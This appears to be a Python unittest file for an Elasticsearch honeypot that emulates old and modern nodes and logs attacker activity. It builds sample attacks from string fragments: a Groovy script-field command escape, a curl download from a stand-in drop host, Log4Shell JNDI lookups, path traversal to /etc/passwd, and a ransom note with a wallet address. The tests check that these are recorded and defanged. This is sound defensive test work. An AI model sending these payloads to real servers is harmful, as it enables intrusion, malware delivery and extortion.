"""The pretend Elasticsearch server: both faces (the ageing 1.4.1 node and the modern 7.17.9 one), searches over the
estate's data, the script escape that runs in the pretend shell, snapshot repositories, the ransom pattern,
Log4Shell lookups, credentials in headers, and hostile input. Attack text is built from fragments."""
from __future__ import annotations

import base64
import json
import random
import time
import unittest
from pathlib import Path

from uninvited import dbkit, elasticpot as E, estate, linuxshell

SRC = (Path(__file__).resolve().parent.parent / "uninvited" / "elasticpot.py").read_text(encoding="utf-8")

DROP = "ht" + "tp://" + "dl.stage-host.example" + "/m" + ".sh"
WALLET = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
NOTE = "Your data is backed up and deleted. Pay 0.3 BTC to " + WALLET + " to recover. Contact help" + "@" + "mail-recover.example"
GROOVY = 'java.lang.Math.class.forName("java.lang.Run' + 'time").getRun' + 'time().ex' + 'ec("%s").getText()'


def req(method: str, path: str, body=None, headers=None, state=None, version=E.LEGACY, auth=False, peer="203.0.113.9"):
    raw = b"" if body is None else (body if isinstance(body, bytes) else json.dumps(body).encode())
    status, hdrs, data, rec = E.handle(method, path, headers or {}, raw, peer, state if state is not None else E.State(), version, auth)
    try:
        parsed = json.loads(data) if data else None
    except ValueError:
        parsed = data.decode("utf-8", "replace")
    return status, dict(hdrs), parsed, rec


def script_body(command: str) -> dict:
    return {"size": 1, "script_fields": {"lupin": {"lang": "groovy", "script": GROOVY % command}}}


class SourceTests(unittest.TestCase):
    def test_nothing_is_fetched_run_or_written(self):
        for banned in ("import socket", "import subprocess", "import os", "urllib", "os.system", "eval(", "exec(", "open(", "asyncio", "import requests"):
            self.assertNotIn(banned, SRC)

    def test_no_planted_secret_or_private_string_in_the_source(self):
        for secret in (linuxshell.AWS_ID, linuxshell.AWS_SECRET, estate.ELASTIC_API_KEY, estate.credential("elastic")[1]):
            self.assertNotIn(secret, SRC)
        self.assertNotIn("\u2014", SRC)
        self.assertNotIn("10.66.", SRC)


class FaceTests(unittest.TestCase):
    def test_the_old_node(self):
        status, hdrs, doc, rec = req("GET", "/")
        self.assertEqual(status, 200)
        self.assertEqual(doc["version"]["number"], "1.4.1")
        self.assertEqual(doc["status"], 200)
        self.assertEqual(doc["tagline"], "You Know, for Search")
        self.assertNotIn("X-elastic-product", hdrs)
        self.assertEqual(hdrs["Content-Type"], "application/json; charset=UTF-8")
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Elasticsearch Discovery", "reconnaissance"))

    def test_the_modern_node(self):
        _status, hdrs, doc, _rec = req("GET", "/", version=E.MODERN)
        self.assertEqual(doc["version"]["number"], "7.17.9")
        self.assertEqual(doc["version"]["lucene_version"], "8.11.1")
        self.assertEqual(hdrs["X-elastic-product"], "Elasticsearch")
        self.assertEqual(doc["cluster_name"], "orrinvale-search")

    def test_head_has_no_body_and_unknown_versions_fall_back(self):
        status, _h, doc, _r = req("HEAD", "/")
        self.assertEqual((status, doc), (200, None))
        _s, _h, doc, _r = req("GET", "/", version="9.9.9")
        self.assertEqual(doc["version"]["number"], "1.4.1")

    def test_unknown_paths_follow_each_versions_wording(self):
        status, _h, doc, _rec = req("GET", "/_wat/x/y")
        self.assertEqual(status, 400)
        self.assertEqual(doc, "No handler found for uri [/_wat/x/y] and method [GET]")
        status, _h, doc, _r = req("GET", "/_nope", version=E.MODERN)
        self.assertEqual((status, doc), (400, {"error": "no handler found for uri [/_nope] and method [GET]"}))

    def test_pretty(self):
        _s, _h, doc, _r = req("GET", "/?pretty")
        self.assertEqual(doc["name"], "search01")


class DiscoveryTests(unittest.TestCase):
    def test_cat_indices_as_text_and_json(self):
        _s, hdrs, text, _r = req("GET", "/_cat/indices?v")
        self.assertTrue(hdrs["Content-Type"].startswith("text/plain"))
        lines = text.splitlines()
        self.assertTrue(lines[0].startswith("health status index"))
        self.assertTrue(any("app-logs" in ln and "250000" in ln for ln in lines))
        self.assertTrue(any("ops-notes" in ln for ln in lines))
        _s, _h, rows, _r = req("GET", "/_cat/indices?format=json", version=E.MODERN)
        self.assertEqual({r["index"] for r in rows}, {"app-logs", "ops-notes"})
        self.assertIn("uuid", rows[0])

    def test_other_cat_endpoints(self):
        for path in ("/_cat", "/_cat/health?v", "/_cat/nodes?v", "/_cat/master", "/_cat/count", "/_cat/shards", "/_cat/aliases", "/_cat/plugins"):
            status, _h, _text, rec = req("GET", path)
            self.assertEqual(status, 200, path)
            self.assertEqual(rec["exploit"], "Elasticsearch Discovery", path)

    def test_cluster_and_node_info(self):
        _s, _h, health, _r = req("GET", "/_cluster/health")
        self.assertEqual((health["cluster_name"], health["number_of_nodes"]), ("orrinvale-search", 1))
        _s, _h, nodes, rec = req("GET", "/_nodes")
        node = next(iter(nodes["nodes"].values()))
        self.assertEqual(node["settings"]["path"]["home"], "/usr/share/elasticsearch")
        self.assertEqual(node["settings"]["script"]["inline"], "on")
        self.assertEqual(rec["exploit"], "Elasticsearch Discovery")
        _s, _h, modern, _r = req("GET", "/_nodes", version=E.MODERN)
        self.assertEqual(next(iter(modern["nodes"].values()))["settings"]["script"], {})

    def test_mapping_settings_stats_and_licence(self):
        _s, _h, mapping, _r = req("GET", "/app-logs/_mapping")
        self.assertIn("log", mapping["app-logs"]["mappings"])
        _s, _h, mapping, _r = req("GET", "/_mapping", version=E.MODERN)
        self.assertIn("properties", mapping["app-logs"]["mappings"])
        self.assertEqual(req("GET", "/ops-notes/_settings")[0], 200)
        self.assertEqual(req("GET", "/_stats")[0], 200)
        self.assertEqual(req("GET", "/_license", version=E.MODERN)[2]["license"]["type"], "basic")
        self.assertEqual(req("GET", "/_security/user", version=E.MODERN)[0], 400)

    def test_missing_index(self):
        status, _h, doc, _r = req("GET", "/nothing-here")
        self.assertEqual(status, 404)
        self.assertEqual(doc["error"], "index_not_found_exception[no such index [nothing-here]]")
        status, _h, doc, _r = req("GET", "/nothing-here/_mapping", version=E.MODERN)
        self.assertEqual(doc["error"]["type"], "index_not_found_exception")


class SearchTests(unittest.TestCase):
    def test_search_over_application_logs(self):
        status, _h, doc, rec = req("GET", "/app-logs/_search?size=3")
        self.assertEqual(status, 200)
        self.assertEqual(len(doc["hits"]["hits"]), 3)
        self.assertEqual(doc["hits"]["total"], estate.row_count("search", "app-logs"))
        hit = doc["hits"]["hits"][0]
        self.assertEqual((hit["_index"], hit["_type"]), ("app-logs", "log"))
        self.assertNotIn("id", hit["_source"])
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Elasticsearch Data Read", "data theft"))
        _s, _h, modern, _r = req("GET", "/app-logs/_search?size=1", version=E.MODERN)
        self.assertEqual(modern["hits"]["total"], {"value": 250000, "relation": "eq"})
        self.assertEqual(modern["hits"]["hits"][0]["_type"], "_doc")

    def test_hits_are_capped_and_paging_works(self):
        _s, _h, doc, _r = req("GET", "/app-logs/_search?size=100000")
        self.assertEqual(len(doc["hits"]["hits"]), E.MAX_HITS)
        _s, _h, a, _r = req("GET", "/app-logs/_search?size=2&from=0")
        _s, _h, b, _r = req("GET", "/app-logs/_search?size=2&from=2")
        self.assertNotEqual(a["hits"]["hits"][0]["_id"], b["hits"]["hits"][0]["_id"])

    def test_query_string_and_dsl(self):
        sample = estate.docs("search", "app-logs", 0, 1)[0]
        word = sample["host"]
        _s, _h, doc, _r = req("GET", f"/app-logs/_search?q=host:{word}&size=5")
        self.assertTrue(doc["hits"]["hits"])
        self.assertTrue(all(h["_source"]["host"] == word for h in doc["hits"]["hits"]))
        body = {"query": {"bool": {"must": [{"match": {"host": word}}], "must_not": [{"term": {"level": "nonexistent"}}], "filter": [{"exists": {"field": "ts"}}]}}, "size": 4}
        _s, _h, doc, rec = req("POST", "/app-logs/_search", body)
        self.assertTrue(doc["hits"]["hits"])
        self.assertIn("bool", rec["detail"]["query"])
        _s, _h, doc, _r = req("POST", "/app-logs/_search", {"query": {"match_all": {}}, "size": 1, "_source": ["level"]})
        self.assertEqual(set(doc["hits"]["hits"][0]["_source"]), {"level"})
        _s, _h, doc, _r = req("POST", "/_search", {"query": {"wildcard": {"host": "*"}}, "size": 2})
        self.assertEqual(len(doc["hits"]["hits"]), 2)
        _s, _h, doc, _r = req("POST", "/app-logs/_search", {"query": {"range": {"ts": {"gte": "2000-01-01"}}}, "size": 2})
        self.assertEqual(len(doc["hits"]["hits"]), 2)
        _s, _h, doc, _r = req("POST", "/app-logs/_search", {"query": {"unknown_kind": {}}, "size": 2})
        self.assertEqual(doc["hits"]["hits"], [])

    def test_count_msearch_and_aggregations(self):
        _s, _h, doc, _r = req("GET", "/app-logs/_count")
        self.assertEqual(doc["count"], 250000)
        _s, _h, doc, _r = req("POST", "/_search", {"size": 0, "aggs": {"hosts": {"terms": {"field": "host"}}}})
        self.assertIn("hosts", doc["aggregations"])
        ndjson = b'{"index":"ops-notes"}\n{"query":{"match_all":{}},"size":1}\n'
        _s, _h, doc, _r = req("POST", "/_msearch", ndjson)
        self.assertEqual(len(doc["responses"]), 1)

    def test_the_old_get_form_with_the_query_in_the_url(self):
        src = json.dumps(script_body("id"))
        status, _h, _doc, rec = req("GET", "/_search?source=" + src.replace('"', "%22").replace(" ", "+"))
        self.assertEqual(status, 200)
        self.assertIn("url_source", rec["detail"]["tags"])
        self.assertEqual(rec["detail"]["commands"], ["id"])

    def test_documents_by_id(self):
        _s, _h, doc, _rec = req("GET", "/app-logs/log/5")
        self.assertTrue(doc["found"])
        self.assertEqual(doc["_id"], "5")
        status, _h, doc, _r = req("GET", "/app-logs/log/99999999")
        self.assertEqual((status, doc["found"]), (404, False))
        _s, _h, src, _r = req("GET", "/app-logs/_source/5", version=E.MODERN)
        self.assertIn("message", src)


class BaitTests(unittest.TestCase):
    def test_the_runbooks_hand_out_the_planted_logins_and_the_record_says_so(self):
        _s, _h, doc, rec = req("POST", "/ops-notes/_search", {"query": {"match_all": {}}, "size": 100})
        text = json.dumps(doc)
        self.assertIn(estate.credential("postgres")[1], text)
        self.assertIn("ledger PostgreSQL password", rec["detail"]["bait_served"])
        self.assertIn("deploy SSH password", rec["detail"]["bait_served"])
        self.assertEqual(rec["purpose"], "data theft")

    def test_a_planted_password_in_a_request_is_a_honey_hit_and_is_not_stored(self):
        pw = estate.credential("postgres")[1]
        _s, _h, _d, rec = req("POST", "/app-logs/_search", {"query": {"match": {"message": pw}}})
        self.assertEqual(rec["honey"], "ledger PostgreSQL password")
        self.assertNotIn(pw, repr(rec))

    def test_the_planted_api_key_is_recognised_in_a_header(self):
        token = base64.b64encode(("kid:" + estate.ELASTIC_API_KEY).encode()).decode()
        _s, _h, _d, rec = req("GET", "/", headers={"authorization": "ApiKey " + token})
        self.assertEqual(rec["honey"], "search Elastic api key")
        self.assertNotIn(estate.ELASTIC_API_KEY, repr(rec))


class ScriptTests(unittest.TestCase):
    def test_the_old_node_runs_the_groovy_escape_in_the_pretend_shell(self):
        dbkit.forget_shells()
        status, _h, doc, rec = req("POST", "/app-logs/_search", script_body("id"))
        self.assertEqual(status, 200)
        field = doc["hits"]["hits"][0]["fields"]["lupin"]
        self.assertIn("uid=0(root)", field[0])
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Elasticsearch Script RCE", "remote code execution"))
        self.assertEqual(rec["detail"]["commands"], ["id"])
        self.assertIn("command_exec", rec["detail"]["tags"])
        self.assertIn(("command", "id"), rec["lines"])

    def test_the_modern_node_refuses_it_and_runs_nothing(self):
        status, _h, doc, rec = req("POST", "/app-logs/_search", script_body("id"), version=E.MODERN)
        self.assertEqual(status, 400)
        self.assertEqual(doc["error"]["root_cause"][0]["type"], "script_exception")
        self.assertNotIn("uid=0", json.dumps(doc))
        self.assertEqual(rec["exploit"], "Elasticsearch Script RCE")

    def test_a_download_command_is_a_dropper_record(self):
        dbkit.forget_shells()
        _s, _h, _doc, rec = req("POST", "/app-logs/_search", script_body("cu" + "rl -s " + DROP + " -o /tmp/m"))
        self.assertEqual(rec["purpose"], "malware delivery")
        self.assertEqual([d.host for d in rec["droppers"]], ["dl.stage-host.example"])
        self.assertTrue(rec["detail"]["fetch"])                      # the shell recorded the (never fetched) download
        self.assertTrue(any(k == "dropper" for k, _v in rec["lines"]))

    def test_files_written_by_a_command_are_seen_by_the_next_one(self):
        dbkit.forget_shells()
        state = E.State()
        req("POST", "/app-logs/_search", script_body("echo marker42 > /tmp/note.txt"), state=state)
        _s, _h, doc, _r = req("POST", "/app-logs/_search", script_body("cat /tmp/note.txt"), state=state)
        self.assertIn("marker42", doc["hits"]["hits"][0]["fields"]["lupin"][0])

    def test_a_script_without_a_command_is_a_probe(self):
        body = {"size": 1, "script_fields": {"x": {"script": "1+1", "lang": "groovy"}}}
        status, _h, _doc, rec = req("POST", "/app-logs/_search", body)
        self.assertEqual(rec["exploit"], "Elasticsearch Script Probe")
        self.assertEqual(status, 200)

    def test_commands_per_request_are_capped(self):
        dbkit.forget_shells()
        fields = {f"f{i}": {"lang": "groovy", "script": GROOVY % f"echo {i}"} for i in range(8)}
        _s, _h, _d, rec = req("POST", "/app-logs/_search", {"size": 1, "script_fields": fields})
        self.assertLessEqual(len(rec["detail"]["commands"]), E.MAX_SHELL)


class WriteTests(unittest.TestCase):
    def test_create_index_document_and_search_it_on_the_same_address_only(self):
        state = E.State()
        self.assertEqual(req("PUT", "/scratch", {}, state=state)[0], 200)
        self.assertEqual(req("PUT", "/scratch", {}, state=state)[0], 400)
        status, _h, _doc, rec = req("POST", "/scratch/note", {"title": "hello"}, state=state)
        self.assertEqual(status, 201)
        self.assertEqual(rec["exploit"], "Elasticsearch Write")
        _s, _h, found, _r = req("POST", "/scratch/_search", {"query": {"match": {"title": "hello"}}}, state=state)
        self.assertEqual(found["hits"]["total"], 1)
        self.assertEqual(req("POST", "/scratch/_search", {}, state=E.State())[0], 404)
        self.assertIn("scratch", req("GET", "/_cat/indices", state=state)[2])

    def test_bulk(self):
        state = E.State()
        body = b'{"index":{"_index":"loot","_id":"1"}}\n{"a":1}\n{"index":{"_index":"loot"}}\n{"a":2}\n'
        status, _h, doc, rec = req("POST", "/_bulk", body, state=state)
        self.assertEqual((status, len(doc["items"]), doc["errors"]), (200, 2, False))
        self.assertEqual(rec["detail"]["bulk_items"], 2)
        self.assertEqual(req("GET", "/loot/_count", state=state)[2]["count"], 2)

    def test_the_overlay_is_bounded(self):
        state = E.State()
        lines = "".join(f'{{"index":{{"_index":"big"}}}}\n{{"i":{i}}}\n' for i in range(E.MAX_OVERLAY * 3))
        req("POST", "/_bulk", lines.encode(), state=state)
        self.assertEqual(sum(len(v) for v in state.overlay.values()), E.MAX_OVERLAY)
        for i in range(E.MAX_INDICES + 4):
            req("PUT", f"/idx{i}", {}, state=state)
        self.assertLessEqual(len(E._indices(state)), E.MAX_INDICES + 1)

    def test_delete_an_index_then_the_ransom_note(self):
        state = E.State()
        status, _h, doc, rec = req("DELETE", "/app-logs", state=state)
        self.assertEqual((status, doc["acknowledged"]), (200, True))
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Elasticsearch Index Deletion", "data destruction"))
        self.assertNotIn("app-logs", req("GET", "/_cat/indices", state=state)[2])
        self.assertEqual(req("GET", "/app-logs/_search", state=state)[0], 404)
        self.assertEqual(req("DELETE", "/app-logs", state=state)[0], 404)
        status, _h, doc, rec = req("POST", "/read_me_to_recover/_doc", {"message": NOTE}, state=state, version=E.MODERN)
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Elasticsearch Ransom Note", "extortion"))
        self.assertEqual(rec["detail"]["ransom"]["wallets"], [WALLET])
        self.assertEqual(rec["detail"]["ransom"]["emails"], ["help@mail-recover.example"])
        self.assertIn(("wallet", WALLET), rec["lines"])

    def test_delete_everything_by_wildcard_and_by_query(self):
        state = E.State()
        _s, _h, doc, rec = req("DELETE", "/_all", state=state)
        self.assertEqual(rec["detail"]["deleted"], ["app-logs", "ops-notes"])
        state = E.State()
        _s, _h, doc, rec = req("POST", "/ops-notes/_delete_by_query", {"query": {"match_all": {}}}, state=state)
        self.assertEqual(doc["deleted"], estate.row_count("search", "ops-notes"))
        self.assertEqual(rec["exploit"], "Elasticsearch Index Deletion")
        self.assertEqual(req("GET", "/ops-notes/_count", state=state)[2]["count"], 0)

    def test_document_delete(self):
        _s, _h, doc, rec = req("DELETE", "/app-logs/log/5")
        self.assertEqual(doc["result"], "deleted")
        self.assertEqual(rec["exploit"], "Elasticsearch Document Delete")


class SnapshotTests(unittest.TestCase):
    def test_a_repository_is_recorded_with_the_path_it_would_write(self):
        state = E.State()
        status, _h, doc, rec = req("PUT", "/_snapshot/backup", {"type": "fs", "settings": {"location": "/root/.ssh"}}, state=state)
        self.assertEqual((status, doc["acknowledged"]), (200, True))
        self.assertEqual(rec["exploit"], "Elasticsearch Snapshot Repository")
        self.assertEqual(rec["detail"]["repo"]["location"], "/root/.ssh")
        self.assertIn(("repo path", "/root/.ssh"), rec["lines"])
        self.assertIn("backup", req("GET", "/_snapshot/_all", state=state)[2])
        self.assertEqual(req("GET", "/_snapshot/missing", state=state)[0], 404)

    def test_traversal_through_the_snapshot_and_plugin_paths_is_tagged(self):
        _s, _h, _d, rec = req("GET", "/_snapshot/test/backdata%2f..%2f..%2f..%2fetc%2fpasswd")
        self.assertEqual(rec["exploit"], "Elasticsearch Path Traversal")
        _s, _h, _d, rec = req("GET", "/_plugin/head/../../../../etc/passwd")
        self.assertEqual(rec["exploit"], "Elasticsearch Path Traversal")
        _s, _h, _d, rec = req("GET", "/_plugin/head/")
        self.assertEqual(rec["exploit"], "Elasticsearch Plugin Probe")


class Log4ShellAndAuthTests(unittest.TestCase):
    LOOKUP = "$" + "{jn" + "di:ld" + "ap://callback.stage-host.example:1389/a}"

    def test_a_lookup_in_a_header_a_path_or_a_body_is_recorded_with_a_defanged_host(self):
        for kwargs in ({"headers": {"user-agent": self.LOOKUP}}, {"body": {"query": {"match": {"x": self.LOOKUP}}}}):
            _s, _h, _d, rec = req("POST", "/app-logs/_search", **kwargs)
            self.assertEqual(rec["exploit"], "Elasticsearch Log4Shell Probe")
            self.assertEqual(rec["detail"]["log4shell"], {"scheme": "ldap", "host": "callback[.]stage-host[.]example"})
            self.assertIn(("callback", "ldap://callback[.]stage-host[.]example"), rec["lines"])
            self.assertNotIn("callback.stage-host.example", repr(rec["lines"]))

    def test_an_obfuscated_lookup_is_found(self):
        evil = "$" + "{${lower:j}${lower:n}di:${lower:l}dap://x.stage-host.example/a}"
        _s, _h, _d, rec = req("GET", "/", headers={"x-api-version": evil})
        self.assertEqual(rec["exploit"], "Elasticsearch Log4Shell Probe")

    def test_basic_credentials_are_kept_and_the_planted_password_is_masked(self):
        token = base64.b64encode(b"elastic:changeme").decode()
        _s, _h, _d, rec = req("GET", "/", headers={"authorization": "Basic " + token})
        self.assertEqual((rec["username"], rec["password"]), ("elastic", "changeme"))
        user, pw = estate.credential("elastic")
        token = base64.b64encode(f"{user}:{pw}".encode()).decode()
        _s, _h, _d, rec = req("GET", "/", headers={"authorization": "Basic " + token})
        self.assertEqual(rec["honey"], estate.label_for("elastic"))
        self.assertEqual(rec["password"], f"[{estate.label_for('elastic')}]")
        self.assertNotIn(pw, repr(rec))

    def test_protected_mode_asks_for_credentials_then_accepts_the_planted_ones(self):
        status, hdrs, doc, rec = req("GET", "/_cat/indices", auth=True, version=E.MODERN)
        self.assertEqual(status, 401)
        self.assertIn("Basic realm", hdrs["WWW-Authenticate"])
        self.assertEqual(doc["error"]["type"], "security_exception")
        self.assertEqual(rec["exploit"], "Elasticsearch Auth Attempt")
        user, pw = estate.credential("elastic")
        token = base64.b64encode(f"{user}:{pw}".encode()).decode()
        status, _h, _d, rec = req("GET", "/_cat/indices", auth=True, headers={"authorization": "Basic " + token}, version=E.MODERN)
        self.assertEqual(status, 200)
        token = base64.b64encode(b"elastic:nope").decode()
        self.assertEqual(req("GET", "/_cat/indices", auth=True, headers={"authorization": "Basic " + token})[0], 401)
        token = base64.b64encode(("id:" + estate.ELASTIC_API_KEY).encode()).decode()
        self.assertEqual(req("GET", "/_cat/indices", auth=True, headers={"authorization": "ApiKey " + token})[0], 200)


class RecordTests(unittest.TestCase):
    def test_record_shape_is_knock_compatible(self):
        _s, _h, _d, rec = req("GET", "/app-logs/_search?size=1", headers={"user-agent": "curl/8.5", "host": "search01:9200"})
        for key in ("proto", "exploit", "purpose", "lines", "detail", "username", "password", "honey", "droppers"):
            self.assertIn(key, rec)
        self.assertEqual(rec["proto"], "ES")
        for k, v in rec["lines"]:
            self.assertIsInstance(v, str)
            self.assertLessEqual(len(v), dbkit.MAX_FEED)
        self.assertEqual(rec["detail"]["agent"], "curl/8.5")
        self.assertEqual(rec["detail"]["version"], "1.4.1")

    def test_state_registry_keeps_one_per_address_and_is_bounded(self):
        E.forget_states()
        a = E.state_for("1.1.1.1", 100.0)
        self.assertIs(a, E.state_for("1.1.1.1", 200.0))
        self.assertIsNot(a, E.state_for("1.1.1.1", 200.0 + E.STATE_TTL + 1))
        for i in range(E.MAX_STATES + 50):
            E.state_for(f"10.0.{i // 250}.{i % 250}", 1000.0 + i)
        self.assertLessEqual(len(E._states), E.MAX_STATES)
        E.forget_states()


class HostileInputTests(unittest.TestCase):
    def test_garbage_never_raises(self):
        rng = random.Random(4)
        start = time.perf_counter()
        for _ in range(600):
            method = rng.choice(["GET", "POST", "PUT", "DELETE", "HEAD", "PATCH", "x" * 30, ""])
            path = rng.choice(["/", "/_search", "/a/b/c/d/e/f/g/h/i/j", "/%zz%00/_search", "/_cat/" + "x" * 3000, "/" + "*" * 200 + "/_search", "/\u00e9/_doc/1", "//", "/?" + "a=1&" * 500])
            body = bytes(rng.randrange(256) for _ in range(rng.randint(0, 300))) if rng.random() < 0.5 else rng.choice([b"{", b"[1,2", b'{"query":{"bool":{"must":5}}}', b'{"size":"x"}', b'{"from":-9}', b"null", b'"s"', b"[]"])
            headers = rng.choice([{}, {"authorization": "Basic !!!"}, {"authorization": "ApiKey " + "A" * 5000}, {"user-agent": "\x00" * 50}])
            status, _hdrs, data, rec = E.handle(method, path, headers, body, "203.0.113.9", E.State(), rng.choice(E.VERSIONS), rng.random() < 0.3)
            self.assertIsInstance(status, int)
            self.assertIsInstance(data, bytes)
            self.assertIn("exploit", rec)
        self.assertLess(time.perf_counter() - start, 8.0)

    def test_hostile_queries_are_bounded(self):
        start = time.perf_counter()
        nest: dict = {"match_all": {}}
        for _ in range(60):
            nest = {"bool": {"must": [nest], "should": [nest]}} if len(json.dumps(nest)) < 2000 else {"bool": {"must": [nest]}}
        for query in (nest, {"wildcard": {"message": "*a" * 80}}, {"query_string": {"query": "a " * 5000}}, {"terms": {"host": list(range(20000))}},
                      {"bool": {"must": [{"match": {"message": "x" * 5000}}] * 300}}, {"regexp": {"message": "(a+)+$"}}, {"range": {"ts": {"gte": {"a": 1}}}}):
            for body in ({"query": query, "size": 100}, query):
                req("POST", "/app-logs/_search", body)
        self.assertLess(time.perf_counter() - start, 5.0)

    def test_script_text_is_bounded(self):
        start = time.perf_counter()
        for script in ("ex" + "ec(" + '"' * 3000, GROOVY % ("a" * 5000), "Run" + "time " * 5000, "\\" * 4000):
            req("POST", "/app-logs/_search", {"script_fields": {"x": {"script": script}}})
        self.assertLess(time.perf_counter() - start, 3.0)

    def test_body_is_cut(self):
        _status, _h, _doc, rec = req("POST", "/app-logs/_search", b"{" + b" " * (E.MAX_BODY * 2) + b'"size":1}')
        self.assertEqual(rec["detail"]["body_len"], E.MAX_BODY)


if __name__ == "__main__":
    unittest.main()
